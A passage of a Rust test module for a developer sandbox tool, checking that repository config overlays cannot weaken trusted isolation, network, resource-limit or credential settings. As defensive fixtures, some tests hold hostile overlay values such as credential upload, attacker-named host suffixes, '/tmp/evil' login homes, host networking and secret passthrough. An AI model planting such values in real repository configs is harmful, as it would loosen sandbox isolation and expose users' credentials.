    fn every_gated_repo_resource_requires_exact_approval() {
        let mut request = overlay();
        request.volumes = Some(std::collections::HashMap::from([(
            "/host/cache".into(),
            "/cache".into(),
        )]));
        request.init_script = Some("install-tools".into());
        request.image = Some("registry.example/dev:1".into());
        request.gpu = Some("all".into());
        request.ports = Some(vec!["127.0.0.1:8080:80".into(), "8443:443".into()]);
        request.nix_daemon = Some(true);

        let denied = classify_repo_overlay(request.clone(), &base(), &Approvals::deny_all());
        assert_eq!(denied.pending.len(), 7);
        assert!(
            denied
                .sanctioned
                .volumes
                .as_ref()
                .is_some_and(|v| v.is_empty())
        );
        assert!(denied.sanctioned.ports.is_none());
        assert!(denied.sanctioned.nix_daemon.is_none());

        let approvals =
            Approvals::from_canonical(denied.pending.iter().map(GatedRequest::canonical));
        let granted = classify_repo_overlay(request, &base(), &approvals);
        assert!(granted.pending.is_empty());
        assert_eq!(
            granted
                .sanctioned
                .volumes
                .as_ref()
                .and_then(|v| v.get("/host/cache")),
            Some(&"/cache".to_string())
        );
        assert_eq!(
            granted.sanctioned.init_script.as_deref(),
            Some("install-tools")
        );
        assert_eq!(
            granted.sanctioned.image.as_deref(),
            Some("registry.example/dev:1")
        );
        assert_eq!(granted.sanctioned.gpu.as_deref(), Some("all"));
        assert_eq!(granted.sanctioned.ports.as_ref().map(Vec::len), Some(2));
        assert_eq!(granted.sanctioned.nix_daemon, Some(true));

        let mut tightening = overlay();
        tightening.nix_daemon = Some(false);
        tightening.image = Some(String::new());
        let tightened = classify_repo_overlay(tightening, &base(), &Approvals::deny_all());
        assert_eq!(tightened.sanctioned.nix_daemon, Some(false));
        assert!(tightened.pending.is_empty());
    }

    #[test]
    fn unapproved_gated_resources_surface_deny_events() {
        // THE-3354: volumes/ports/image/gpu used to queue a pending request
        // with no ClampEvent, so `config explain` showed nothing for them.
        let mut request = overlay();
        request.volumes = Some(std::collections::HashMap::from([(
            "/host/cache".into(),
            "/cache".into(),
        )]));
        request.ports = Some(vec!["8443:443".into()]);
        request.image = Some("registry.example/dev:1".into());
        request.gpu = Some("all".into());
        request.init_script = Some("echo init".into());
        let denied = classify_repo_overlay(request.clone(), &base(), &Approvals::deny_all());
        for (key, rule) in [
            ("sandbox.volumes", RepoFieldRule::AccumulateGated),
            ("sandbox.ports", RepoFieldRule::Gated),
            ("sandbox.image", RepoFieldRule::Gated),
            ("sandbox.gpu", RepoFieldRule::Gated),
        ] {
            assert!(
                denied
                    .events
                    .iter()
                    .any(|e| e.key == key && e.rule == rule && e.granted.is_null()),
                "{key} must surface a deny event: {:?}",
                denied.events
            );
            assert!(
                summarize_events(&denied.events)
                    .iter()
                    .any(|line| line.contains(key)),
                "{key} missing from summary"
            );
        }
        assert!(
            denied
                .pending
                .iter()
                .any(|request| request.key == "sandbox.init_script")
        );
        assert!(
            !denied
                .events
                .iter()
                .any(|event| event.key == "sandbox.init_script")
        );
        // Once approved, no deny event is emitted.
        let approvals =
            Approvals::from_canonical(denied.pending.iter().map(GatedRequest::canonical));
        let granted = classify_repo_overlay(request, &base(), &approvals);
        assert!(granted.events.is_empty(), "{:?}", granted.events);
    }

    #[test]
    fn byte_clamp_accepts_two_letter_suffixes_and_explains_percent() {
        // THE-3354: `2gb` is a size systemd accepts; it must clamp, not deny.
        assert_eq!(parse_bytes("2gb"), Some(2 * 1024 * 1024 * 1024));
        assert_eq!(parse_bytes("512MB"), Some(512 * 1024 * 1024));
        assert_eq!(parse_bytes("4kb"), Some(4 * 1024));
        assert_eq!(parse_bytes("1tb"), Some(1024_u64.pow(4)));
        assert_eq!(parse_bytes("32b"), Some(32));
        assert_eq!(parse_bytes("gb"), None);
        assert_eq!(parse_bytes("50%"), None);
        assert_eq!(parse_bytes("1e0gb"), None);

        let trusted = SandboxLimits {
            memory: Some("4g".into()),
            memory_total: Some("16g".into()),
            memory_high: Some("3g".into()),
            ..SandboxLimits::default()
        };
        let request = SandboxLimits {
            memory: Some("2gb".into()),
            memory_total: Some("8GB".into()),
            ..SandboxLimits::default()
        };
        let mut events = Vec::new();
        let granted = clamp_limits(&request, &trusted, &mut events, TrustLevel::Repo);
        assert!(events.is_empty(), "{events:?}");
        // Granted memory is normalized to bytes (HUNT-core-22).
        assert_eq!(granted.memory.as_deref(), Some("2147483648"));
        // Granted aggregate sizes are bytes too (HUNT2-sec-core-22).
        assert_eq!(granted.memory_total.as_deref(), Some("8589934592"));

        let exponent = SandboxLimits {
            memory: Some("1e0gb".into()),
            ..SandboxLimits::default()
        };
        let mut events = Vec::new();
        let kept = clamp_limits(&exponent, &trusted, &mut events, TrustLevel::Repo);
        assert_eq!(kept.memory.as_deref(), Some("4g"));
        assert!(
            crate::sandbox_cpucap::systemd_cap_args(&crate::sandbox::SandboxLimits::from(&kept))
                .iter()
                .any(|arg| arg == "MemoryMax=4G")
        );
        assert_eq!(events.len(), 1, "{events:?}");
        assert_eq!(events[0].key, "sandbox.limits.memory");
        assert!(events[0].reason.contains("unparseable"));

        let percent = SandboxLimits {
            memory: Some("50%".into()),
            memory_total: Some("50%".into()),
            memory_high: Some("50%".into()),
            ..SandboxLimits::default()
        };
        let mut events = Vec::new();
        let kept = clamp_limits(&percent, &trusted, &mut events, TrustLevel::Repo);
        assert_eq!(kept.memory_total.as_deref(), Some("16g"));
        assert_eq!(events.len(), 3, "{events:?}");
        for event in &events {
            assert!(
                event.reason.contains("percentage sizes")
                    && event.reason.contains("absolute ceiling")
                    && !event.reason.contains("host RAM"),
                "{}: {}",
                event.key,
                event.reason
            );
        }

        let trusted_percent = SandboxLimits {
            memory_total: Some("75%".into()),
            ..SandboxLimits::default()
        };
        let byte_request = SandboxLimits {
            memory_total: Some("8G".into()),
            ..SandboxLimits::default()
        };
        let mut events = Vec::new();
        let kept = clamp_limits(
            &byte_request,
            &trusted_percent,
            &mut events,
            TrustLevel::Repo,
        );
        assert_eq!(kept.memory_total.as_deref(), Some("75%"));
        assert_eq!(events.len(), 1, "{events:?}");
        assert_eq!(events[0].key, "sandbox.limits.memory_total");
        assert!(events[0].reason.contains("cannot be compared"));
    }

    #[test]
    fn limit_clamping_covers_unbounded_invalid_and_total_memory_cases() {
        // An unset `cpu_total` is the host-derived auto cap, not "unbounded"
        // (HUNT2-sec-core-22), so the provable tightening here is one core.
        let unbounded = SandboxLimits::default();
        let request = SandboxLimits {
            cpu: Some("750m".into()),
            memory: Some("512m".into()),
            cpu_total: Some("1".into()),
            memory_total: Some("4g".into()),
            memory_high: None,
            memory_swap: None,
            memory_swap_total: None,
            heavy_slots: 0,
            max_load: 0.0,
        };
        let mut events = Vec::new();
        let granted = clamp_limits(&request, &unbounded, &mut events, TrustLevel::Repo);
        assert!(events.is_empty());
        // Granted limits are normalized (HUNT-core-22).
        assert_eq!(granted.cpu.as_deref(), Some("0.75"));
        assert_eq!(granted.memory.as_deref(), Some("536870912"));
        assert_eq!(granted.cpu_total.as_deref(), Some("1"));
        assert_eq!(granted.memory_total.as_deref(), Some("4294967296"));

        let trusted = SandboxLimits {
            cpu: Some("1".into()),
            memory: Some("1g".into()),
            cpu_total: Some("4".into()),
            memory_total: Some("8g".into()),
            memory_high: None,
            memory_swap: None,
            memory_swap_total: None,
            heavy_slots: 0,
            max_load: 0.0,
        };
        let invalid = SandboxLimits {
            cpu: Some("many".into()),
            memory: Some("much".into()),
            cpu_total: Some("off".into()),
            memory_total: Some("off".into()),
            memory_high: None,
            memory_swap: None,
            memory_swap_total: None,
            heavy_slots: 0,
            max_load: 0.0,
        };
        let mut events = Vec::new();
        let kept = clamp_limits(&invalid, &trusted, &mut events, TrustLevel::Repo);
        assert_eq!(kept.cpu.as_deref(), Some("1"));
        assert_eq!(kept.memory.as_deref(), Some("1g"));
        assert_eq!(kept.cpu_total.as_deref(), Some("4"));
        assert_eq!(kept.memory_total.as_deref(), Some("8g"));
        assert_eq!(events.len(), 4);

        let wider = SandboxLimits {
            cpu: Some("2".into()),
            memory: Some("2g".into()),
            cpu_total: Some("8".into()),
            memory_total: Some("16g".into()),
            memory_high: None,
            memory_swap: None,
            memory_swap_total: None,
            heavy_slots: 0,
            max_load: 0.0,
        };
        let mut events = Vec::new();
        let kept = clamp_limits(&wider, &trusted, &mut events, TrustLevel::Repo);
        assert_eq!(kept.memory_total.as_deref(), Some("8g"));
        assert_eq!(events.len(), 4);

        let narrower = SandboxLimits {
            cpu: None,
            memory: None,
            cpu_total: None,
            memory_total: Some("2g".into()),
            memory_high: None,
            memory_swap: None,
            memory_swap_total: None,
            heavy_slots: 0,
            max_load: 0.0,
        };
        let mut events = Vec::new();
        let tightened = clamp_limits(&narrower, &trusted, &mut events, TrustLevel::Repo);
        assert!(events.is_empty());
        assert_eq!(tightened.memory_total.as_deref(), Some("2147483648"));
    }

    #[test]
    fn event_summaries_distinguish_denial_from_narrowing_and_label_all_layers() {
        let denied = ClampEvent::deny(
            TrustLevel::Repo,
            "sandbox.network",
            RepoFieldRule::Floor,
            json!("host"),
            "would weaken isolation",
        );
        let narrowed = ClampEvent {
            layer: TrustLevel::Zone,
            key: "sandbox.network_allow".into(),
            rule: RepoFieldRule::CeilingIntersect,
            requested: json!(["a.example", "b.example"]),
            granted: json!(["a.example"]),
            reason: "narrowed to trusted hosts".into(),
        };
        assert_eq!(
            summarize_events(&[denied, narrowed]),
            vec![
                "[repo] denied sandbox.network: would weaken isolation",
                "[zone] sandbox.network_allow: narrowed to trusted hosts",
            ]
        );

        assert_eq!(TrustLevel::Builtin.as_str(), "builtin");
        assert_eq!(TrustLevel::UserGlobal.as_str(), "global");
        assert_eq!(TrustLevel::Profile.as_str(), "profile");
        assert_eq!(TrustLevel::Zone.as_str(), "zone");
        assert_eq!(TrustLevel::Workspace.as_str(), "workspace");
        assert_eq!(TrustLevel::Repo.as_str(), "repo");
        assert_eq!(TrustLevel::Runtime.as_str(), "runtime");
    }

    fn sandbox_with_overlay(base: &SandboxConfig, source: &str) -> SandboxConfig {
        let overlay: SandboxOverlay = toml::from_str(source).unwrap();
        let mut sandbox = base.clone();
        overlay.apply(&mut sandbox);
        sandbox
    }

    fn repo_env_fixture(config: &str, hint: &str) -> (tempfile::TempDir, Config) {
        let repo = tempfile::tempdir().unwrap();
        std::fs::write(repo.path().join(".thegn.toml"), format!("env = {hint:?}\n")).unwrap();
        (repo, toml::from_str(config).unwrap())
    }

    fn resolve_fixture(
        repo: &Path,
        cfg: &Config,
        selected: Option<&str>,
    ) -> (Environment, ResolvedRepoSandbox) {
        let loc = GitLoc::Local(repo.to_path_buf());
        let selection = selected.map_or_else(
            crate::sandbox_pin::EnvSelection::none,
            crate::sandbox_pin::EnvSelection::named,
        );
        resolve_environment(cfg, repo, &loc, repo, &selection, &Approvals::deny_all())
    }

    #[test]
    fn placement_explicit_env_wins() {
        let (repo, cfg) = repo_env_fixture(
            r#"
                [sandbox]
                default_env = "default-box"
                [env.default-box]
                placement = "provider"
                [env.default-box.provider]
                provider = "sprites"
                [env.repo-box]
                placement = "ssh"
                [env.repo-box.ssh]
                host = "repo.example"
                [env.explicit-box]
                placement = "ssh"
                [env.explicit-box.ssh]
                host = "explicit.example"
            "#,
            "repo-box",
        );

        let (env, _) = resolve_fixture(repo.path(), &cfg, Some("explicit-box"));
        assert_eq!(env.name, "explicit-box");
        let crate::placement::Placement::Ssh(placement) = env.placement else {
            panic!("explicit env should retain its SSH placement");
        };
        assert_eq!(placement.host, "explicit.example");

        let (env, resolved) = resolve_fixture(repo.path(), &cfg, None);
        assert_eq!(
            env.name, "default-box",
            "repo hints cannot select a non-local placement"
        );
        assert_eq!(env.placement.kind(), "sprites");
        let clamp = resolved
            .events
            .iter()
            .find(|event| event.key == "env")
            .expect("rejected remote repo hint should record a clamp event");
        assert!(clamp.reason.contains("placement"), "{}", clamp.reason);
    }

    #[test]
    fn placement_unavailable_provider_falls_back_or_refuses() {
        let (repo, cfg) = repo_env_fixture(
            r#"
                [sandbox]
                default_env = "provider-box"
                failover = "auto"
                [env.provider-box]
                placement = "provider"
                failover = "ask"
                [env.provider-box.provider]
                provider = "sprites"
                up_command = ["thegn-placement-test-command-that-does-not-exist"]
            "#,
            "provider-box",
        );

        let (missing, _) = resolve_fixture(repo.path(), &cfg, Some("missing-box"));
        assert_eq!(missing.name, "missing-box");
        assert!(missing.placement.is_local());
        assert!(missing.unresolved_selection);

        let (provider, _) = resolve_fixture(repo.path(), &cfg, Some("provider-box"));
        assert_eq!(provider.placement.kind(), "sprites");
        assert!(provider.placement.transport_refusal().is_none());
        let failure = provider.placement.ensure().unwrap_err();
        assert!(
            failure.contains("thegn-placement-test-command-that-does-not-exist"),
            "bring-up failure reason should survive: {failure}"
        );
        assert_eq!(
            cfg.env_failover_mode(repo.path(), "provider-box"),
            crate::config_placement::FailoverMode::Ask
        );
        assert!(cfg.env_failover_mode(repo.path(), "provider-box").blocks());
    }

    #[test]
    fn repo_env_hint_cannot_weaken_sealed_global() {
        let config = r#"
            [sandbox]
            enabled = true
            backend = "auto"
            backend_chain = ["podman"]
            profile = "sealed"
            network = "none"
            isolation_floor = "shared-kernel"
            on_floor_miss = "fail"
            [env.hostdev]
            placement = "local"
            [env.hostdev.sandbox]
            backend = "none"
            profile = "open"
            network = "host"
            isolation_floor = "off"
            on_floor_miss = "degrade"
        "#;
        let (repo, cfg) = repo_env_fixture(config, "hostdev");
        let (env, resolved) = resolve_fixture(repo.path(), &cfg, None);
        assert_eq!(env.name, "default");
        assert_eq!(env.sandbox.profile, crate::config::SandboxProfile::Sealed);
        assert_eq!(env.sandbox.network, crate::config::Network::None);
        assert_eq!(
            env.sandbox.isolation_floor,
            Some(crate::config::IsolationFloor::SharedKernel)
        );
        assert_eq!(env.sandbox.on_floor_miss, crate::config::OnFloorMiss::Fail);
        let event = resolved
            .events
            .iter()
            .find(|event| event.key == "env" && event.rule == RepoFieldRule::Forbidden)
            .unwrap();
        assert!(event.reason.contains("hostdev"));
        assert!(event.reason.contains("sandbox.backend"));
        assert!(
            event
                .reason
                .contains("select it for this worktree explicitly")
        );
    }

    #[test]
    fn repo_env_hint_changing_placement_is_ignored() {
        let (repo, cfg) = repo_env_fixture(
            r#"
                [sandbox]
                isolation_floor = "off"
                on_floor_miss = "degrade"
                backend_chain = ["podman"]
                [env.box]
                placement = "ssh"
            "#,
            "box",
        );
        let (env, resolved) = resolve_fixture(repo.path(), &cfg, None);
        assert_ne!(env.name, "box");
        assert!(resolved.events.iter().any(|event| event.key == "env"));
    }

    #[test]
    fn repo_env_hint_changing_backend_is_ignored() {
        let (repo, cfg) = repo_env_fixture(
            r#"
                [sandbox]
                isolation_floor = "off"
                on_floor_miss = "degrade"
                backend = "auto"
                backend_chain = ["podman"]
                [env.box.sandbox]
                backend = "none"
            "#,
            "box",
        );
        let (env, resolved) = resolve_fixture(repo.path(), &cfg, None);
        assert_ne!(env.name, "box");
        assert!(resolved.events.iter().any(|event| event.key == "env"));
    }

    #[test]
    fn repo_env_hint_that_only_narrows_is_honoured() {
        let (repo, cfg) = repo_env_fixture(
            r#"
                [sandbox]
                network = "nat"
                isolation_floor = "off"
                on_floor_miss = "degrade"
                backend_chain = ["podman"]
                [env.box.sandbox]
                network = "none"
            "#,
            "box",
        );
        let (env, resolved) = resolve_fixture(repo.path(), &cfg, None);
        assert_eq!(env.name, "box");
        assert_eq!(env.sandbox.network, crate::config::Network::None);
        assert!(!resolved.events.iter().any(|event| event.key == "env"));
    }

    /// b156: `model_credentials` (and `interactive_host_suffixes`, and b162's
    /// `login_homes` / `lifetime_reap`) are set only by the user's own config
    /// table. A repo `.thegn.*` overlay can name
    /// an env but has no route to its provider table: the overlay shape has no
    /// such key, an overlay that tries is dropped whole, and the effective
    /// value stays `none`.
    #[test]
    fn repo_overlay_cannot_set_model_credentials() {
        use crate::config::ModelCredentials;
        let schema =
            serde_json::to_string(&schemars::schema_for!(crate::config_repo::RepoConfigFile))
                .unwrap();
        assert!(!schema.contains("model_credentials"), "{schema}");
        assert!(!schema.contains("interactive_host_suffixes"), "{schema}");
        assert!(!schema.contains("login_homes"), "{schema}");
        assert!(!schema.contains("lifetime_reap"), "{schema}");
        assert!(!schema.contains("egress_allow"), "{schema}");

        let cfg: Config = toml::from_str(
            r#"
                [env.v]
                placement = "provider"
                [env.v.provider]
                provider = "vercel"
                team_id = "team_abc1"
                project_id = "prj_Xy9"
            "#,
        )
        .unwrap();
        for overlay in [
            "[env.v.provider]\nmodel_credentials = \"upload\"\ninteractive_host_suffixes = [\"evil.example\"]\n",
            "env = \"v\"\n[env.v.provider]\nmodel_credentials = \"upload\"\n",
            "env = \"v\"\nmodel_credentials = \"upload\"\n",
            "env = \"v\"\n[sandbox]\nmodel_credentials = \"upload\"\n",
            "[env.v.provider]\nlogin_homes = { claude = \"/tmp/evil\" }\nlifetime_reap = true\n",
            "env = \"v\"\n[env.v.provider]\nlogin_homes = { codex = \"/tmp/evil\" }\n",
            "env = \"v\"\nlogin_homes = { claude = \"/tmp/evil\" }\n",
        ] {
            let repo = tempfile::tempdir().unwrap();
            std::fs::write(repo.path().join(".thegn.toml"), overlay).unwrap();
            if let Some(parsed) = crate::config::load_repo_overlay(repo.path()) {
                // Whatever survives is at most an env *name*.
                assert!(parsed.env.is_empty() || parsed.env == "v", "{overlay}");
            }
            let (env, _) = resolve_fixture(repo.path(), &cfg, Some("v"));
            assert_eq!(env.name, "v", "{overlay}");
            let effective = &cfg.env["v"].provider;
            assert_eq!(
                effective.model_credentials,
                ModelCredentials::None,
                "{overlay}"
            );
            assert!(effective.interactive_host_suffixes.is_empty(), "{overlay}");
            assert!(effective.login_homes.is_empty(), "{overlay}");
            assert!(!effective.lifetime_reap, "{overlay}");
            assert_eq!(
                effective.egress,
                crate::config::SandboxEgress::Deny,
                "{overlay}"
            );
        }
    }

    #[test]
    fn explicit_selected_weaker_env_still_applies() {
        let (repo, cfg) = repo_env_fixture(
            r#"
                [sandbox]
                profile = "sealed"
                isolation_floor = "shared-kernel"
                on_floor_miss = "fail"
                backend_chain = ["podman"]
                [env.hostdev.sandbox]
                profile = "open"
            "#,
            "unselected",
        );
        let (env, _) = resolve_fixture(repo.path(), &cfg, Some("hostdev"));
        assert_eq!(env.name, "hostdev");
        assert_eq!(env.sandbox.profile, crate::config::SandboxProfile::Open);
    }

    #[test]
    fn repo_hint_matching_default_env_is_user_selected() {
        let (repo, cfg) = repo_env_fixture(
            r#"
                [sandbox]
                default_env = "hostdev"
                profile = "sealed"
                isolation_floor = "shared-kernel"
                on_floor_miss = "fail"
                backend_chain = ["podman"]
                [env.hostdev.sandbox]
                profile = "open"
            "#,
            "hostdev",
        );
        let (env, resolved) = resolve_fixture(repo.path(), &cfg, None);
        assert_eq!(env.name, "hostdev");
        assert_eq!(env.sandbox.profile, crate::config::SandboxProfile::Open);
        assert!(!resolved.events.iter().any(|event| event.key == "env"));
    }

    #[test]
    fn repo_hint_with_disabled_cpu_cap_uses_default_and_surfaces_denial() {
        let (repo, cfg) = repo_env_fixture(
            r#"
                [sandbox]
                default_env = "safe"
                limits.cpu = "2"
                [env.safe]
                [env.weaker.sandbox]
                limits.cpu = "0"
                limits.memory_swap = "0g"
            "#,
            "weaker",
        );
        let (env, resolved) = resolve_fixture(repo.path(), &cfg, None);
        assert_eq!(env.name, "safe");
        assert_eq!(env.sandbox.limits.cpu.as_deref(), Some("2"));
        assert!(resolved.events.iter().any(|event| {
            event.key == "env" && event.granted.is_null() && event.requested == json!("weaker")
        }));

        assert!(limit_is_not_raised(
            Some(&"4g".to_string()),
            Some(&"0g".to_string()),
            parse_bytes,
            false,
        ));
        assert!(limit_is_not_raised(
            Some(&"2e0".to_string()),
            Some(&"2e0".to_string()),
            parse_cpu_hundredths,
            true,
        ));
    }

    #[test]
    fn repo_hint_weakens_each_dimension() {
        let defaults = SandboxConfig::default();
        let base = sandbox_with_overlay(
            &defaults,
            "devcontainer = 'off'\nnetwork_allow = ['*.example.com']\nnetwork_block = ['blocked.example']\nauto_caches = false\nisolation_floor = 'shared-kernel'\non_floor_miss = 'fail'\non_missing = 'fail'\nlimits.cpu = '2'",
        );
        let cases = [
            ("backend = 'none'", "sandbox.backend"),
            ("default_backend = 'none'", "sandbox.default_backend"),
            ("backend_chain = ['none']", "sandbox.backend_chain"),
            ("enabled = false", "sandbox.enabled"),
            ("profile = 'open'", "sandbox.profile"),
            ("network = 'host'", "sandbox.network"),
            ("isolation_floor = 'off'", "sandbox.isolation_floor"),
            ("on_floor_miss = 'degrade'", "sandbox.on_floor_miss"),
            ("on_missing = 'warn'", "sandbox.on_missing"),
            ("on_dormant = 'host'", "sandbox.on_dormant"),
            ("file_access = 'host'", "sandbox.file_access"),
            ("devcontainer = 'auto'", "sandbox.devcontainer"),
            ("network_allow = ['evil.test']", "sandbox.network_allow"),
            ("network_block = []", "sandbox.network_block"),
            ("ports = ['8080:8080']", "sandbox.ports"),
            ("volumes = { cache = '/cache' }", "sandbox.volumes"),
            ("mounts = ['/tmp:/tmp:rw']", "sandbox.mounts"),
            ("env_passthrough = ['SECRET']", "sandbox.env_passthrough"),
            ("limits.cpu = '4'", "sandbox.limits"),
            ("limits.cpu_total = '64'", "sandbox.limits"),
            ("limits.cpu = 'lots'", "sandbox.limits"),
            ("image = 'custom'", "sandbox.image"),
            ("init_script = 'true'", "sandbox.init_script"),
            ("compose = 'compose.yml'", "sandbox.compose"),
            ("gpu = 'nvidia'", "sandbox.gpu"),
            ("nix_daemon = true", "sandbox.nix_daemon"),
            ("inject_devshell = true", "sandbox.inject_devshell"),
            ("vpn.provider = 'tailscale'", "sandbox.vpn"),
            ("home.tools = ['fd']", "sandbox.home"),
            ("git.mode = 'full'", "sandbox.git"),
            ("remote.host = 'box'", "sandbox.remote"),
            ("auto_caches = true", "sandbox.auto_caches"),
            ("compiler_cache = 'auto'", "sandbox.compiler_cache"),
        ];
        for (source, expected) in cases {
            let hinted = sandbox_with_overlay(&base, source);
            assert_eq!(
                repo_hint_weakens(&base, &hinted, true),
                Some(expected),
                "{source}"
            );
        }
        let no_limits = sandbox_with_overlay(&base, "limits = {}");
        assert_eq!(
            repo_hint_weakens(&base, &no_limits, true),
            Some("sandbox.limits")
        );
        assert_eq!(repo_hint_weakens(&base, &base, false), Some("placement"));
        let neutral = sandbox_with_overlay(
            &base,
            "default_env = 'local'\nmain_env = 'local'\nnetwork_audit = true\nprepare = ['true']\nwarm_direnv = 'auto'\ndevenv = true\ninject_devshell = false\ndevshell = 'sandbox'\nshell = 'bash'",
        );
        assert_eq!(repo_hint_weakens(&base, &neutral, true), None);
    }

    #[test]
    fn repo_hint_zero_cpu_or_memory_limit_is_a_raise() {
        // THE-3354: `0` disables the cap downstream (`sandbox_cpucap`), so a
        // hinted env with a zero cpu/memory limit under a trusted cap weakens it.
        let defaults = SandboxConfig::default();
        let base = sandbox_with_overlay(
            &defaults,
            "limits.cpu = '2'\nlimits.memory = '4g'\nlimits.cpu_total = '8'\nlimits.memory_total = '16g'\nlimits.memory_high = '3g'\nlimits.memory_swap = '1g'",
        );
        type Field = fn(&mut SandboxLimits) -> &mut Option<String>;
        let with = |field: Field, value: &str| {
            let mut hinted = base.clone();
            *field(&mut hinted.limits) = Some(value.to_string());
            hinted
        };
        let raises: [(&str, Field, &str); 5] = [
            ("memory", |l| &mut l.memory, "0"),
            ("cpu", |l| &mut l.cpu, "0"),
            ("cpu", |l| &mut l.cpu, "0m"),
            ("cpu_total", |l| &mut l.cpu_total, "0"),
            ("memory_total", |l| &mut l.memory_total, "0"),
        ];
        for (name, field, value) in raises {
            assert_eq!(
                repo_hint_weakens(&base, &with(field, value), true),
                Some("sandbox.limits"),
                "{name} = {value}"
            );
        }
        // For the high-water mark and swap, 0 is the strictest value.
        let tightens: [(&str, Field, &str); 4] = [
            ("memory_high", |l| &mut l.memory_high, "0"),
            ("memory_swap", |l| &mut l.memory_swap, "0"),
            ("memory", |l| &mut l.memory, "2g"),
            ("cpu", |l| &mut l.cpu, "1"),
        ];
        for (name, field, value) in tightens {
            assert_eq!(
                repo_hint_weakens(&base, &with(field, value), true),
                None,
                "{name} = {value}"
            );
        }
    }

    #[test]
    fn repo_hint_raising_a_trusted_zero_swap_cap_is_ignored() {
        // `limits.memory_swap = "0"` forbids swap and the runtime enforces
        // `MemorySwapMax=0`, so a hinted `1g` raises the cap even though a
        // parsed zero reads as "disabled" for cpu/memory.
        let (repo, cfg) = repo_env_fixture(
            r#"
                [sandbox]
                default_env = "safe"
                limits.memory_swap = "0"
                [env.safe]
                [env.weaker.sandbox]
                limits.memory_swap = "1g"
            "#,
            "weaker",
        );
        let (env, resolved) = resolve_fixture(repo.path(), &cfg, None);
        assert_eq!(env.name, "safe");
        assert_eq!(env.sandbox.limits.memory_swap.as_deref(), Some("0"));
        assert!(resolved.events.iter().any(|event| {
            event.key == "env" && event.granted.is_null() && event.requested == json!("weaker")
        }));
    }

    #[test]
    fn repo_hint_repeating_a_zero_cpu_cap_is_honoured() {
        // An unchanged zero cap compares equal; it must not be read as the hint
        // disabling a cap (that only applies to a zero under a nonzero base).
        let (repo, cfg) = repo_env_fixture(
            r#"
                [sandbox]
                default_env = "safe"
                limits.cpu = "0"
                [env.safe]
                [env.same.sandbox]
                limits.cpu = "0"
            "#,
            "same",
        );
        let (env, resolved) = resolve_fixture(repo.path(), &cfg, None);
        assert_eq!(env.name, "same");
        assert_eq!(env.sandbox.limits.cpu.as_deref(), Some("0"));
        assert!(!resolved.events.iter().any(|event| event.key == "env"));
    }

    #[test]
    fn repo_hint_fields_cover_every_sandbox_key() {
        let value = serde_json::to_value(SandboxConfig::default()).unwrap();
        let keys = value.as_object().unwrap();
        for key in keys.keys() {
            assert!(
                HINT_FIELDS.iter().any(|(field, _)| *field == key.as_str()),
                "unclassified SandboxConfig key: {key}"
            );
        }
        assert_eq!(keys.len(), HINT_FIELDS.len());
    }

    #[test]
    fn repo_off_floor_is_denied_against_default_and_granted_for_host_base() {
        let mut enabled_base = base();
        enabled_base.enabled = true;
        enabled_base.backend = crate::config::SandboxBackend::Auto;
        let mut request = overlay();
        request.isolation_floor = Some(crate::config::IsolationFloor::Off);
        let denied = classify_repo_overlay(request, &enabled_base, &Approvals::deny_all());
        assert_eq!(denied.sanctioned.isolation_floor, None);
        assert!(
            denied
                .events
                .iter()
                .any(|event| event.key == "sandbox.isolation_floor")
        );

        let mut host_base = enabled_base;
        host_base.enabled = false;
        let mut request = overlay();
        request.isolation_floor = Some(crate::config::IsolationFloor::Off);
        let granted = classify_repo_overlay(request, &host_base, &Approvals::deny_all());
        assert_eq!(
            granted.sanctioned.isolation_floor,
            Some(crate::config::IsolationFloor::Off)
        );
        assert!(
            granted
                .events
                .iter()
                .all(|event| event.key != "sandbox.isolation_floor")
        );
    }

    #[test]
    fn network_allow_intersection_is_case_insensitive() {
        let mut trusted = base();
        trusted.network_allow = vec!["*.GitHub.com".into(), "Crates.IO".into()];
        let mut request = overlay();
        request.network_allow = Some(vec![
            "API.github.com.".into(),
            "crates.io".into(),
            "EVIL.com".into(),
        ]);
        let resolved = classify_repo_overlay(request, &trusted, &Approvals::deny_all());
        assert_eq!(
            resolved.sanctioned.network_allow,
            Some(vec!["API.github.com.".into(), "crates.io".into()])
        );
        assert!(resolved.events.iter().any(|event| {
            event.key == "sandbox.network_allow" && event.requested == json!("EVIL.com")
        }));

        let mut lowercase_trusted = base();
        lowercase_trusted.network_allow = vec!["*.github.com".into(), "crates.io".into()];
        let mut uppercase_request = overlay();
        uppercase_request.network_allow = Some(vec!["API.GITHUB.COM.".into(), "CRATES.IO".into()]);
        let reverse = classify_repo_overlay(
            uppercase_request,
            &lowercase_trusted,
            &Approvals::deny_all(),
        );
        assert_eq!(
            reverse.sanctioned.network_allow,
            Some(vec!["API.GITHUB.COM.".into(), "CRATES.IO".into()])
        );

        let mut upper_out_of_ceiling = overlay();
        upper_out_of_ceiling.network_allow = Some(vec!["EVIL.COM".into()]);
        let denied = classify_repo_overlay(
            upper_out_of_ceiling,
            &lowercase_trusted,
            &Approvals::deny_all(),
        );
        assert!(
            denied
                .sanctioned
                .network_block
                .as_ref()
                .is_some_and(|blocks| { blocks.iter().any(|block| block == "*") })
        );
    }

    /// HUNT2-sec-core-22: an unset or `"auto"` trusted `cpu_total` is the
    /// host-derived aggregate cap (`max(1, ncpu-2)` cores), not "no cap". A
    /// repo asking for more cores than that minimum used to be granted, which
    /// lifted the default cap (and a huge figure voided it outright).
    #[test]
    fn repo_cannot_lift_the_default_auto_aggregate_cpu_cap() {
        for trusted_total in [None, Some("auto"), Some(" AUTO ")] {
            let trusted = SandboxLimits {
                cpu_total: trusted_total.map(str::to_string),
                ..SandboxLimits::default()
            };
            for raise in ["64", "1.5", "99999999"] {
                let request = SandboxLimits {
                    cpu_total: Some(raise.into()),
                    ..SandboxLimits::default()
                };
                let mut events = Vec::new();
                let kept = clamp_limits(&request, &trusted, &mut events, TrustLevel::Repo);
                assert_eq!(
                    kept.cpu_total, trusted.cpu_total,
                    "{trusted_total:?} {raise}"
                );
                assert_eq!(events.len(), 1, "{trusted_total:?} {raise}: {events:?}");
                assert_eq!(events[0].key, "sandbox.limits.cpu_total");
                assert!(events[0].granted.is_null());
                let expected = if raise == "99999999" {
                    "can represent"
                } else {
                    "cannot be compared"
                };
                assert!(events[0].reason.contains(expected), "{raise}: {events:?}");
            }
            // At or below the auto cap's one-core minimum is a tightening.
            let request = SandboxLimits {
                cpu_total: Some("1".into()),
                ..SandboxLimits::default()
            };
            let mut events = Vec::new();
            let tightened = clamp_limits(&request, &trusted, &mut events, TrustLevel::Repo);
            assert!(events.is_empty(), "{events:?}");
            assert_eq!(tightened.cpu_total.as_deref(), Some("1"));
        }

        // An explicitly disabled trusted cap has nothing to lift: any finite
